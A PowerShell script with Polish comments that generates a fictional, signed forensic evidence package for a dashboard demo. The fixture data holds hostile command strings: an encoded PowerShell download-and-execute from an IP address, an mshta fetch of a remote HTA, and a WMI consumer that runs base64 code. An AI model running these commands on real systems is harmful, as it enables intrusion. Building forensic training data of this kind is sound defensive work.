<#
.SYNOPSIS
    Generuje syntetyczna, podpisana paczke dowodowa do demonstracji dashboardu (dziala tez na Linuksie).

.DESCRIPTION
    Dane sa w calosci fikcyjne (host DESKTOP-DEMO01), ale ukladaja sie w spojny scenariusz incydentu:
      1. 2026-12-01 - uzytkownik pobiera "fakture" z serwisu do wymiany plikow,
      2. uruchamia sie loader, ktory zaklada ukryte zadanie (technika Tarrask) i subskrypcje WMI,
      3. atakujacy uzywa narzedzi Mimikatz, PsExec i rclone (slady w Prefetch),
      4. dane sa kopiowane na pendrive (historia USB).
    Paczka jest podpisywana jednorazowym certyfikatem tworzonym w pamieci (bez magazynu certyfikatow).

.PARAMETER OutputPath
    Katalog docelowy paczki.

.PARAMETER Seed
    Ziarno generatora liczb losowych (ta sama wartosc = te same dane).

.EXAMPLE
    ./tools/New-DemoPackage.ps1 -OutputPath ./evidence
#>
[CmdletBinding()]
param(
    [string]$OutputPath = (Join-Path (Get-Location).ProviderPath 'evidence'),
    [int]$Seed = 42
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

Import-Module (Join-Path $PSScriptRoot '../collector/ForensicTriage/ForensicTriage.psd1') -Force
$module = Get-Module ForensicTriage
$rng = New-Object System.Random($Seed)
$base = New-Object DateTime(2026, 12, 1, 8, 0, 0, [DateTimeKind]::Utc)

function Get-Iso([DateTime]$Date) { return $Date.ToString('o', [Globalization.CultureInfo]::InvariantCulture) }
function Get-RandomTime([int]$MaxDays) { return $base.AddDays(-$MaxDays).AddMinutes($rng.Next(0, ($MaxDays + 9) * 24 * 60)) }

# ------------------------------------------------------------------ USB
$usbDevices = @(
    [pscustomobject][ordered]@{ DeviceType = 'Disk'; Vendor = 'SanDisk'; Product = 'Cruzer Blade'; Revision = '1.00'; SerialNumber = '4C530001150929105455'; SerialIsGenerated = $false; FriendlyName = 'SanDisk Cruzer Blade USB Device'; ContainerId = '{7d2a1f5e-0b1c-4b8e-9a0d-1f2e3d4c5b6a}'; DriveLetter = 'E:'; VolumeName = 'BACKUP'; FirstInstallUtc = Get-Iso $base.AddDays(-40).AddHours(2); FirstInstallSource = 'Registry Properties 0064'; LastConnectedUtc = Get-Iso $base.AddDays(3).AddHours(6).AddMinutes(12); LastConnectedSource = 'Registry Properties 0066'; LastRemovedUtc = Get-Iso $base.AddDays(3).AddHours(6).AddMinutes(41); LastRemovedSource = 'Registry Properties 0067'; KeyLastWriteUtc = Get-Iso $base.AddDays(3).AddHours(6).AddMinutes(41); DeviceClassId = 'Disk&Ven_SanDisk&Prod_Cruzer_Blade&Rev_1.00'; InstanceId = '4C530001150929105455&0' }
    [pscustomobject][ordered]@{ DeviceType = 'Disk'; Vendor = 'Kingston'; Product = 'DataTraveler 3.0'; Revision = 'PMAP'; SerialNumber = '60A44C3FAE22EEA0797900F7'; SerialIsGenerated = $false; FriendlyName = 'Kingston DataTraveler 3.0 USB Device'; ContainerId = '{1a2b3c4d-5e6f-4a1b-8c2d-3e4f5a6b7c8d}'; DriveLetter = 'F:'; VolumeName = 'KINGSTON'; FirstInstallUtc = Get-Iso $base.AddDays(3).AddHours(5).AddMinutes(55); FirstInstallSource = 'Registry Properties 0064'; LastConnectedUtc = Get-Iso $base.AddDays(3).AddHours(5).AddMinutes(55); LastConnectedSource = 'Registry Properties 0066'; LastRemovedUtc = Get-Iso $base.AddDays(3).AddHours(7).AddMinutes(3); LastRemovedSource = 'Registry Properties 0067'; KeyLastWriteUtc = Get-Iso $base.AddDays(3).AddHours(7).AddMinutes(3); DeviceClassId = 'Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP'; InstanceId = '60A44C3FAE22EEA0797900F7&0' }
    [pscustomobject][ordered]@{ DeviceType = 'Disk'; Vendor = 'Generic'; Product = 'Flash Disk'; Revision = '8.07'; SerialNumber = '7&2A61A3B5'; SerialIsGenerated = $true; FriendlyName = 'Generic Flash Disk USB Device'; ContainerId = '{9f8e7d6c-5b4a-4c3d-2e1f-0a9b8c7d6e5f}'; DriveLetter = $null; VolumeName = $null; FirstInstallUtc = Get-Iso $base.AddDays(-120); FirstInstallSource = 'setupapi.dev.log (local time -> UTC)'; LastConnectedUtc = Get-Iso $base.AddDays(-118); LastConnectedSource = 'USBSTOR key LastWriteTime (approximation)'; LastRemovedUtc = $null; LastRemovedSource = $null; KeyLastWriteUtc = Get-Iso $base.AddDays(-118); DeviceClassId = 'Disk&Ven_Generic&Prod_Flash_Disk&Rev_8.07'; InstanceId = '7&2A61A3B5&0' }
)

$usbEvents = New-Object System.Collections.Generic.List[object]
foreach ($e in @(
        @{ T = $base.AddDays(-40).AddHours(2); A = 'Connected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 15623782400 }
        @{ T = $base.AddDays(-40).AddHours(4); A = 'Disconnected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 0 }
        @{ T = $base.AddDays(-12).AddHours(1); A = 'Connected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 15623782400 }
        @{ T = $base.AddDays(-12).AddHours(3); A = 'Disconnected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 0 }
        @{ T = $base.AddDays(3).AddHours(5).AddMinutes(55); A = 'Connected'; M = 'Kingston'; Mo = 'DataTraveler 3.0'; S = '60A44C3FAE22EEA0797900F7'; C = 61872793600 }
        @{ T = $base.AddDays(3).AddHours(6).AddMinutes(12); A = 'Connected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 15623782400 }
        @{ T = $base.AddDays(3).AddHours(6).AddMinutes(41); A = 'Disconnected'; M = 'SanDisk'; Mo = 'Cruzer Blade'; S = '4C530001150929105455'; C = 0 }
        @{ T = $base.AddDays(3).AddHours(7).AddMinutes(3); A = 'Disconnected'; M = 'Kingston'; Mo = 'DataTraveler 3.0'; S = '60A44C3FAE22EEA0797900F7'; C = 0 }
    )) {
    $usbEvents.Add([pscustomobject][ordered]@{ TimeCreatedUtc = Get-Iso $e.T; Action = $e.A; Manufacturer = $e.M; Model = $e.Mo; Revision = ''; SerialNumber = $e.S; CapacityBytes = $e.C; IsUsb = $true; BusType = '7'; DiskNumber = '1'; ParentId = "USB\VID_0781&PID_5567\$($e.S)" })
}

# ------------------------------------------------------------------ Zadania harmonogramu
$tasks = New-Object System.Collections.Generic.List[object]
$msTasks = @(
    @('\Microsoft\Windows\Defrag\ScheduledDefrag', '%windir%\system32\defrag.exe -c -h -o -$'),
    @('\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan', 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MpCmdRun.exe Scan -ScheduleJob -ScanTrigger 55'),
    @('\Microsoft\Windows\UpdateOrchestrator\Schedule Scan', '%systemroot%\system32\usoclient.exe StartScan'),
    @('\Microsoft\Windows\DiskCleanup\SilentCleanup', '%windir%\system32\cleanmgr.exe /autoclean /d %systemdrive%'),
    @('\Microsoft\Windows\Application Experience\ProgramDataUpdater', '%windir%\system32\compattelrunner.exe -maintenance'),
    @('\Microsoft\Windows\Time Synchronization\SynchronizeTime', '%windir%\system32\sc.exe start w32time task_started'),
    @('\Microsoft\Windows\WindowsUpdate\Scheduled Start', 'C:\Windows\system32\sc.exe start wuauserv'),
    @('\Microsoft\Windows\Maintenance\WinSAT', '%windir%\system32\winsat.exe formal -cancelable'),
    @('\Microsoft\Windows\Chkdsk\ProactiveScan', 'ComHandler: {CF4270F5-2E43-4468-83B3-A8C45BB33EA1}'),
    @('\Microsoft\Windows\Registry\RegIdleBackup', 'ComHandler: {CA767AA8-9157-4604-B64B-40747123D5F2}'),
    @('\MicrosoftEdgeUpdateTaskMachineUA', 'C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /ua /installsource scheduler'),
    @('\GoogleUpdateTaskMachineCore', 'C:\Program Files (x86)\Google\Update\GoogleUpdate.exe /c'),
    @('\OneDrive Reporting Task-S-1-5-21-1004336348-1177238915-682003330-1001', '%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe /reporting')
)
foreach ($t in $msTasks) {
    $cmd = $t[1]
    $isMs = $t[0] -like '\Microsoft\*'
    $baseScore = 0; $reasons = @()
    if (-not $isMs) { $baseScore = 5; $reasons = @('Zadanie spoza folderu \Microsoft\') }
    $risk = Measure-SuspiciousCommand -CommandLine $cmd -BaseScore $baseScore -BaseReasons $reasons
    $created = Get-RandomTime 300
    $tasks.Add([pscustomobject][ordered]@{
            TaskPath = $t[0]; Source = 'Xml+Registry'; Enabled = $true; Hidden = $false; Author = 'Microsoft Corporation'; Description = ''
            RegistrationDate = $created.ToString('yyyy-MM-ddTHH:mm:ss'); UserId = 'S-1-5-18'; RunLevel = 'LeastPrivilege'; Triggers = @('CalendarTrigger')
            Actions = @("Exec: $cmd"); ActionsFromRegistry = $null; TaskId = "{$([guid]::new($rng.Next(), 1, 2, 3, 4, 5, 6, 7, 8, 9, 10))}"; TreeIndex = 3; TreeHasSD = $true
            CreatedUtc = Get-Iso $created; LastRunUtc = Get-Iso (Get-RandomTime 3); LastSuccessfulRunUtc = $null; XmlModifiedUtc = Get-Iso $created; RegistryLastWriteUtc = Get-Iso $created
            IsMicrosoft = $isMs; RiskScore = $risk.Score; RiskLevel = $risk.Level; RiskReasons = $risk.Reasons
        })
}

$evilArgs = '-NoP -NonI -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA4ADUALgAxADkAOAAuADEAMAAwAC4ANwA3AC8AYQAnACkA'
$riskTarrask = Measure-SuspiciousCommand -CommandLine "powershell.exe $evilArgs" -BaseScore 105 -BaseReasons @(
    'Hidden=true w definicji XML', 'Brak wartosci SD w TaskCache\Tree (technika Tarrask - zadanie niewidoczne w schtasks/GUI)',
    'Zadanie nie jest widoczne przez API Harmonogramu (Get-ScheduledTask)', 'Zadanie spoza folderu \Microsoft\', 'Uruchamiane jako SYSTEM / z najwyzszymi uprawnieniami')
$tasks.Add([pscustomobject][ordered]@{
        TaskPath = '\Microsoft\Windows\UpdateOrchestrator\UsoSvcHealth'; Source = 'Xml+Registry'; Enabled = $true; Hidden = $true; Author = 'Microsoft Corporation'; Description = 'Keeps Update Orchestrator healthy'
        RegistrationDate = $base.AddHours(1).AddMinutes(7).ToString('yyyy-MM-ddTHH:mm:ss'); UserId = 'S-1-5-18'; RunLevel = 'HighestAvailable'; Triggers = @('BootTrigger', 'TimeTrigger')
        Actions = @("Exec: powershell.exe $evilArgs"); ActionsFromRegistry = "Author | powershell.exe | $evilArgs"; TaskId = '{5E1A9C2B-77D4-4F1E-9B0A-3C6D8E2F4A10}'; TreeIndex = 0; TreeHasSD = $false
        CreatedUtc = Get-Iso $base.AddHours(1).AddMinutes(7); LastRunUtc = Get-Iso $base.AddDays(8).AddHours(1); LastSuccessfulRunUtc = Get-Iso $base.AddDays(8).AddHours(1)
        XmlModifiedUtc = Get-Iso $base.AddHours(1).AddMinutes(7); RegistryLastWriteUtc = Get-Iso $base.AddHours(1).AddMinutes(8)
        IsMicrosoft = $true; RiskScore = $riskTarrask.Score; RiskLevel = $riskTarrask.Level; RiskReasons = $riskTarrask.Reasons
    })
$riskRegOnly = Measure-SuspiciousCommand -CommandLine 'mshta.exe http://185.198.100.77/upd.hta' -BaseScore 35 -BaseReasons @('Zadanie zarejestrowane w rejestrze, ale brak pliku XML', 'Zadanie spoza folderu \Microsoft\')
$tasks.Add([pscustomobject][ordered]@{
        TaskPath = '\AdobeFlashSync'; Source = 'RegistryOnly'; Enabled = $null; Hidden = $null; Author = $null; Description = $null; RegistrationDate = $null; UserId = $null; RunLevel = $null; Triggers = $null; Actions = $null
        ActionsFromRegistry = 'Author | mshta.exe | http://185.198.100.77/upd.hta'; TaskId = '{0B7C3E91-2D4A-4E8F-A1B2-C3D4E5F60718}'; TreeIndex = 2; TreeHasSD = $true
        CreatedUtc = Get-Iso $base.AddHours(1).AddMinutes(9); LastRunUtc = Get-Iso $base.AddDays(1); LastSuccessfulRunUtc = $null; XmlModifiedUtc = $null; RegistryLastWriteUtc = Get-Iso $base.AddHours(1).AddMinutes(9)
        IsMicrosoft = $false; RiskScore = $riskRegOnly.Score; RiskLevel = $riskRegOnly.Level; RiskReasons = $riskRegOnly.Reasons
    })
$riskMedium = Measure-SuspiciousCommand -CommandLine 'C:\Users\Public\Libraries\sync.vbs' -BaseScore 5 -BaseReasons @('Zadanie spoza folderu \Microsoft\')
$tasks.Add([pscustomobject][ordered]@{
        TaskPath = '\Libraries Sync'; Source = 'Xml+Registry'; Enabled = $true; Hidden = $false; Author = 'DESKTOP-DEMO01\jdoe'; Description = ''; RegistrationDate = $base.AddDays(2).ToString('yyyy-MM-ddTHH:mm:ss')
        UserId = 'S-1-5-21-1004336348-1177238915-682003330-1001'; RunLevel = 'LeastPrivilege'; Triggers = @('LogonTrigger'); Actions = @('Exec: wscript.exe C:\Users\Public\Libraries\sync.vbs'); ActionsFromRegistry = $null
        TaskId = '{AF3E2C1D-0B9A-4877-8665-544332211000}'; TreeIndex = 3; TreeHasSD = $true; CreatedUtc = Get-Iso $base.AddDays(2); LastRunUtc = Get-Iso $base.AddDays(8); LastSuccessfulRunUtc = $null
        XmlModifiedUtc = Get-Iso $base.AddDays(2); RegistryLastWriteUtc = Get-Iso $base.AddDays(2); IsMicrosoft = $false
        RiskScore = ($riskMedium.Score + 20); RiskLevel = 'Medium'; RiskReasons = @($riskMedium.Reasons + 'Windows Script Host (wscript/cscript)')
    })

# ------------------------------------------------------------------ WMI
$wmiPayload = 'powershell.exe -NoP -w hidden -c "IEX ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String((gp HKCU:\Software\Classes\Updater).d)))"'
$wmiRisk = Measure-SuspiciousCommand -CommandLine $wmiPayload -BaseScore 55 -BaseReasons @('CommandLineEventConsumer uruchamia polecenie', 'Wyzwalacz oparty o czas pracy systemu (typowy dla malware)')
$wmi = @(
    [pscustomobject][ordered]@{ Namespace = 'root\subscription'; Type = 'Binding'; FilterName = 'SCM Event Log Filter'; Query = 'select * from MSFT_SCMEventLogEvent'; QueryLanguage = 'WQL'; ConsumerType = 'NTEventLogEventConsumer'; ConsumerName = 'SCM Event Log Consumer'; Payload = 'Source: Service Control Manager EventID: 0'; CreatorSid = 'S-1-5-32-544'; KnownGood = $true; RiskScore = 0; RiskLevel = 'Info'; RiskReasons = @('Znany wpis systemu Windows') }
    [pscustomobject][ordered]@{ Namespace = 'root\subscription'; Type = 'Binding'; FilterName = 'WindowsUpdateHealth'; Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240"; QueryLanguage = 'WQL'; ConsumerType = 'CommandLineEventConsumer'; ConsumerName = 'WindowsUpdateHealth'; Payload = $wmiPayload; CreatorSid = 'S-1-5-21-1004336348-1177238915-682003330-500'; KnownGood = $false; RiskScore = $wmiRisk.Score; RiskLevel = $wmiRisk.Level; RiskReasons = $wmiRisk.Reasons }
)

# ------------------------------------------------------------------ Prefetch
$prefetch = New-Object System.Collections.Generic.List[object]
$normal = @('CHROME.EXE', 'MSEDGE.EXE', 'EXPLORER.EXE', 'OUTLOOK.EXE', 'WINWORD.EXE', 'EXCEL.EXE', 'TEAMS.EXE', 'NOTEPAD.EXE', 'SVCHOST.EXE', 'TASKMGR.EXE',
    'ONEDRIVE.EXE', 'SEARCHAPP.EXE', 'RUNTIMEBROKER.EXE', 'CONHOST.EXE', 'DLLHOST.EXE', 'BACKGROUNDTASKHOST.EXE', 'SMARTSCREEN.EXE', 'MPCMDRUN.EXE', 'CMD.EXE',
    'POWERSHELL.EXE', 'SETTINGSYNCHOST.EXE', 'CALC.EXE', 'MSPAINT.EXE', 'ACRORD32.EXE', 'VLC.EXE', 'SPOTIFY.EXE', 'CODE.EXE', 'GIT.EXE', 'SLACK.EXE', 'ZOOM.EXE')
foreach ($exe in $normal) {
    $runCount = $rng.Next(3, 400)
    $times = @(1..([Math]::Min(8, $runCount)) | ForEach-Object { Get-RandomTime 30 } | Sort-Object -Descending)
    $dir = '\WINDOWS\SYSTEM32'
    if ($exe -in @('CHROME.EXE', 'MSEDGE.EXE', 'OUTLOOK.EXE', 'WINWORD.EXE', 'EXCEL.EXE', 'TEAMS.EXE', 'ACRORD32.EXE', 'VLC.EXE', 'CODE.EXE', 'GIT.EXE', 'ZOOM.EXE')) { $dir = '\PROGRAM FILES\APP' }
    if ($exe -in @('SPOTIFY.EXE', 'SLACK.EXE', 'ONEDRIVE.EXE')) { $dir = '\USERS\JDOE\APPDATA\LOCAL\APP' }
    $path = "\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}$dir\$exe"
    $risk = Measure-SuspiciousCommand -CommandLine $path
    $prefetch.Add([pscustomobject][ordered]@{
            FileName = "$exe-$('{0:X8}' -f $rng.Next())`.pf"; ExecutableName = $exe; ExecutablePath = $path; PrefetchHash = ('{0:X8}' -f $rng.Next()); FormatVersion = 'v31-variant1'; Compressed = $true
            RunCount = $runCount; LastRunUtc = Get-Iso $times[0]; LastRunTimesUtc = @($times | ForEach-Object { Get-Iso $_ })
            Volumes = @([pscustomobject]@{ DevicePath = '\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}'; SerialNumber = '5A6B7C8D'; CreationTimeUtc = Get-Iso $base.AddDays(-400) })
            ReferencedFileCount = $rng.Next(20, 160); ReferencedFiles = @("\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}\WINDOWS\SYSTEM32\NTDLL.DLL", $path)
            RiskScore = $risk.Score; RiskLevel = $risk.Level; RiskReasons = $risk.Reasons
            FileCreatedUtc = Get-Iso $base.AddDays(-200); FileModifiedUtc = Get-Iso $times[0]
        })
}
$attack = @(
    @{ Exe = 'INVOICE_2026_11.PDF.EXE'; Dir = '\USERS\JDOE\DOWNLOADS'; Times = @($base.AddHours(1).AddMinutes(5)); Count = 1; Tool = $false }
    @{ Exe = 'MIMIKATZ.EXE'; Dir = '\USERS\PUBLIC\LIBRARIES'; Times = @($base.AddDays(1).AddHours(14).AddMinutes(2), $base.AddDays(1).AddHours(14).AddMinutes(20)); Count = 2; Tool = $true }
    @{ Exe = 'PSEXESVC.EXE'; Dir = '\WINDOWS'; Times = @($base.AddDays(2).AddHours(9).AddMinutes(30)); Count = 1; Tool = $true }
    @{ Exe = 'ADFIND.EXE'; Dir = '\PERFLOGS'; Times = @($base.AddDays(2).AddHours(9).AddMinutes(45)); Count = 1; Tool = $true }
    @{ Exe = 'RCLONE.EXE'; Dir = '\USERS\PUBLIC\LIBRARIES'; Times = @($base.AddDays(3).AddHours(6).AddMinutes(15), $base.AddDays(3).AddHours(6).AddMinutes(16), $base.AddDays(3).AddHours(6).AddMinutes(30)); Count = 3; Tool = $true }
    @{ Exe = 'CERTUTIL.EXE'; Dir = '\WINDOWS\SYSTEM32'; Times = @($base.AddHours(1).AddMinutes(6)); Count = 1; Tool = $false }
    @{ Exe = 'MSHTA.EXE'; Dir = '\WINDOWS\SYSTEM32'; Times = @($base.AddDays(1), $base.AddHours(1).AddMinutes(10)); Count = 2; Tool = $false }
)
foreach ($a in $attack) {
    $path = "\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}$($a.Dir)\$($a.Exe)"
    $bs = 0; $br = @()
    if ($a.Tool) { $bs = 50; $br = @("Nazwa znanego narzedzia ofensywnego/zdalnego dostepu ($($a.Exe))") }
    $risk = Measure-SuspiciousCommand -CommandLine "$path $($a.Exe)" -BaseScore $bs -BaseReasons $br
    $sorted = @($a.Times | Sort-Object -Descending)
    $prefetch.Add([pscustomobject][ordered]@{
            FileName = "$($a.Exe)-$('{0:X8}' -f $rng.Next())`.pf"; ExecutableName = $a.Exe; ExecutablePath = $path; PrefetchHash = ('{0:X8}' -f $rng.Next()); FormatVersion = 'v31-variant1'; Compressed = $true
            RunCount = $a.Count; LastRunUtc = Get-Iso $sorted[0]; LastRunTimesUtc = @($sorted | ForEach-Object { Get-Iso $_ })
            Volumes = @([pscustomobject]@{ DevicePath = '\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}'; SerialNumber = '5A6B7C8D'; CreationTimeUtc = Get-Iso $base.AddDays(-400) })
            ReferencedFileCount = $rng.Next(10, 60); ReferencedFiles = @("\VOLUME{01d9a4c1b2e3f405-5a6b7c8d}\WINDOWS\SYSTEM32\NTDLL.DLL", $path)
            RiskScore = $risk.Score; RiskLevel = $risk.Level; RiskReasons = $risk.Reasons
            FileCreatedUtc = Get-Iso $sorted[-1]; FileModifiedUtc = Get-Iso $sorted[0]
        })
}

# ------------------------------------------------------------------ Historia przegladarek
$history = New-Object System.Collections.Generic.List[object]
$sites = @('https://outlook.office.com/mail/', 'https://www.google.com/search?q=quarterly+report', 'https://github.com/', 'https://stackoverflow.com/questions',
    'https://www.youtube.com/', 'https://en.wikipedia.org/wiki/Incident_response', 'https://teams.microsoft.com/', 'https://www.linkedin.com/feed/',
    'https://news.ycombinator.com/', 'https://docs.python.org/3/', 'https://learn.microsoft.com/powershell/', 'https://www.bbc.com/news')
$transitions = @('LINK', 'LINK', 'LINK', 'TYPED', 'AUTO_BOOKMARK', 'RELOAD', 'GENERATED')
for ($i = 0; $i -lt 420; $i++) {
    $url = $sites[$rng.Next($sites.Count)]
    $history.Add([pscustomobject][ordered]@{
            VisitTimeUtc = Get-Iso (Get-RandomTime 25); Browser = @('Chrome', 'Edge')[$rng.Next(2)]; User = 'jdoe'; Profile = 'Default'
            Url = $url; Title = ($url -replace '^https://(www\.)?', '' -replace '/.*$', ''); Transition = $transitions[$rng.Next($transitions.Count)]
            VisitDurationSec = [Math]::Round($rng.NextDouble() * 300, 1); VisitCount = $rng.Next(1, 90); TypedCount = $rng.Next(0, 5)
        })
}
foreach ($s in @(
        @{ T = $base.AddMinutes(52); U = 'https://mail.example-webmail.test/inbox/msg/88213'; Ti = 'Faktura 11/2026 - pilne'; Tr = 'LINK' }
        @{ T = $base.AddMinutes(58); U = 'https://files.share-drop.test/d/7Hq2xLm/invoice_2026_11.zip'; Ti = 'invoice_2026_11.zip - ShareDrop'; Tr = 'LINK' }
        @{ T = $base.AddHours(1).AddMinutes(1); U = 'https://files.share-drop.test/download/7Hq2xLm'; Ti = 'Downloading...'; Tr = 'GENERATED' }
        @{ T = $base.AddDays(2).AddHours(9); U = 'https://pastebin.test/raw/Xk29sLqP'; Ti = 'Pastebin RAW'; Tr = 'TYPED' }
        @{ T = $base.AddDays(3).AddHours(6).AddMinutes(10); U = 'https://rclone.org/downloads/'; Ti = 'Rclone downloads'; Tr = 'TYPED' }
        @{ T = $base.AddDays(3).AddHours(6).AddMinutes(18); U = 'https://dashboard.ngrok.test/get-started'; Ti = 'ngrok - Setup'; Tr = 'TYPED' }
    )) {
    $history.Add([pscustomobject][ordered]@{ VisitTimeUtc = Get-Iso $s.T; Browser = 'Chrome'; User = 'jdoe'; Profile = 'Default'; Url = $s.U; Title = $s.Ti; Transition = $s.Tr; VisitDurationSec = 12.5; VisitCount = 1; TypedCount = 0 })
}
$historySorted = @($history | Sort-Object VisitTimeUtc)

# ------------------------------------------------------------------ Zapis i paczka
$stamp = '20261209T101500Z'
$packageName = "Triage_DESKTOP-DEMO01_$stamp"
if (-not (Test-Path -LiteralPath $OutputPath)) { New-Item -ItemType Directory -Path $OutputPath -Force | Out-Null }
$OutputPath = (Resolve-Path -LiteralPath $OutputPath).ProviderPath
$work = Join-Path $OutputPath "$packageName.work"
$zip = Join-Path $OutputPath "$packageName.zip"
foreach ($old in @($work, $zip, "$zip.sha256")) {
    if (Test-Path -LiteralPath $old) { Remove-Item -LiteralPath $old -Recurse -Force }
}
$artifactsDir = Join-Path $work 'artifacts'
New-Item -ItemType Directory -Path $artifactsDir, (Join-Path $work 'logs'), (Join-Path $work 'raw') -Force | Out-Null

$artifactData = [ordered]@{
    usb_devices          = @{ Collector = 'Usb'; Data = $usbDevices; Description = 'Pamieci USB z rejestru USBSTOR (pierwsze/ostatnie podlaczenie)' }
    usb_partition_events = @{ Collector = 'Usb'; Data = $usbEvents.ToArray(); Description = 'Zdarzenia podlaczenia dyskow (Partition/Diagnostic 1006)' }
    scheduled_tasks      = @{ Collector = 'Tasks'; Data = $tasks.ToArray(); Description = 'Zadania harmonogramu (XML + TaskCache + API) z ocena ryzyka' }
    wmi_persistence      = @{ Collector = 'Wmi'; Data = $wmi; Description = 'Trwale subskrypcje zdarzen WMI (filtry, konsumenci, powiazania)' }
    prefetch             = @{ Collector = 'Prefetch'; Data = $prefetch.ToArray(); Description = 'Pliki Prefetch: programy, liczba i czasy uruchomien' }
    browser_history      = @{ Collector = 'Browser'; Data = $historySorted; Description = 'Historia odwiedzin Chrome/Edge/Brave/Firefox' }
}
$index = New-Object System.Collections.Generic.List[object]
foreach ($name in $artifactData.Keys) {
    $entry = $artifactData[$name]
    & $module { param($n, $d, $dir) Export-TriageArtifact -Name $n -InputObject $d -Directory $dir } $name $entry.Data $artifactsDir
    $index.Add([pscustomobject][ordered]@{ name = $name; collector = $entry.Collector; file = "artifacts/$name.json"; records = @($entry.Data).Count; description = $entry.Description })
}

$steps = @(
    [pscustomobject][ordered]@{ Name = 'Usb'; Status = 'Success'; Records = $usbDevices.Count + $usbEvents.Count; DurationMs = 812; Warnings = @(); Error = $null }
    [pscustomobject][ordered]@{ Name = 'Tasks'; Status = 'Success'; Records = $tasks.Count; DurationMs = 1460; Warnings = @(); Error = $null }
    [pscustomobject][ordered]@{ Name = 'Wmi'; Status = 'Success'; Records = $wmi.Count; DurationMs = 3105; Warnings = @(); Error = $null }
    [pscustomobject][ordered]@{ Name = 'Prefetch'; Status = 'Success'; Records = $prefetch.Count; DurationMs = 2247; Warnings = @(); Error = $null }
    [pscustomobject][ordered]@{ Name = 'Browser'; Status = 'Partial'; Records = $historySorted.Count; DurationMs = 1932; Warnings = @("Firefox / jdoe / x7k2.default: brak tabeli moz_historyvisits"); Error = $null }
)
$case = [ordered]@{
    caseId = 'DEMO-2026-001'; examiner = 'Demo Analyst'; tool = 'ForensicTriage'; toolVersion = '1.0.0'
    host = [ordered]@{ hostName = 'DESKTOP-DEMO01'; domain = 'WORKGROUP'; currentUser = 'ir-admin'; osCaption = 'Microsoft Windows 11 Pro'; osVersion = 'Microsoft Windows NT 10.0.26100.0'; osBuild = '26100'; installDate = Get-Iso $base.AddDays(-400); lastBootUtc = Get-Iso $base.AddDays(7); timeZone = 'Central European Standard Time'; utcOffset = '01:00:00'; architecture = 'AMD64' }
    collection = [ordered]@{ startedUtc = '2026-12-09T10:15:00.0000000Z'; finishedUtc = '2026-12-09T10:15:10.0000000Z'; durationSec = 10.0; isAdministrator = $true; powerShellVersion = '5.1.26100.2161'; powerShellEdition = 'Desktop'; collectorsRequested = @('Usb', 'Tasks', 'Wmi', 'Prefetch', 'Browser') }
    steps = $steps
    artifacts = $index.ToArray()
    demo = $true
}
[IO.File]::WriteAllText((Join-Path $work 'case.json'), (ConvertTo-Json -InputObject $case -Depth 6), (New-Object Text.UTF8Encoding($false)))
[IO.File]::WriteAllText((Join-Path $work 'logs/collection.jsonl'), '{"timestamp":"2026-12-09T10:15:00.000Z","level":"Info","step":"","message":"Demo package generated by tools/New-DemoPackage.ps1"}' + "`n", (New-Object Text.UTF8Encoding($false)))
[IO.File]::WriteAllText((Join-Path $work 'raw/README.txt'), "Paczka demonstracyjna - brak surowych kopii plikow.`n", (New-Object Text.UTF8Encoding($false)))

# Jednorazowy certyfikat w pamieci (CertificateRequest dziala na Windows i Linuksie)
$rsa = [Security.Cryptography.RSA]::Create(3072)
$request = New-Object Security.Cryptography.X509Certificates.CertificateRequest('CN=ForensicTriage Demo Signing', $rsa, [Security.Cryptography.HashAlgorithmName]::SHA256, [Security.Cryptography.RSASignaturePadding]::Pkcs1)
$eku = New-Object Security.Cryptography.OidCollection
[void]$eku.Add((New-Object Security.Cryptography.Oid('1.3.6.1.5.5.7.3.3')))
$request.CertificateExtensions.Add((New-Object Security.Cryptography.X509Certificates.X509EnhancedKeyUsageExtension($eku, $false)))
$temp = $request.CreateSelfSigned([DateTimeOffset]::UtcNow.AddMinutes(-5), [DateTimeOffset]::UtcNow.AddYears(1))
$cert = New-Object Security.Cryptography.X509Certificates.X509Certificate2($temp.Export('Pfx', 'demo'), 'demo', 'Exportable')

$package = New-EvidencePackage -SourcePath $work -DestinationPath $zip -Certificate $cert -CaseId 'DEMO-2026-001' -HostName 'DESKTOP-DEMO01'
Remove-Item -LiteralPath $work -Recurse -Force

Write-Host "[+] Paczka demonstracyjna: $($package.PackagePath)" -ForegroundColor Green
Write-Host "    SHA-256: $($package.Sha256)"
Write-Host "    Podpis : $($package.SignerThumbprint) (certyfikat jednorazowy)"
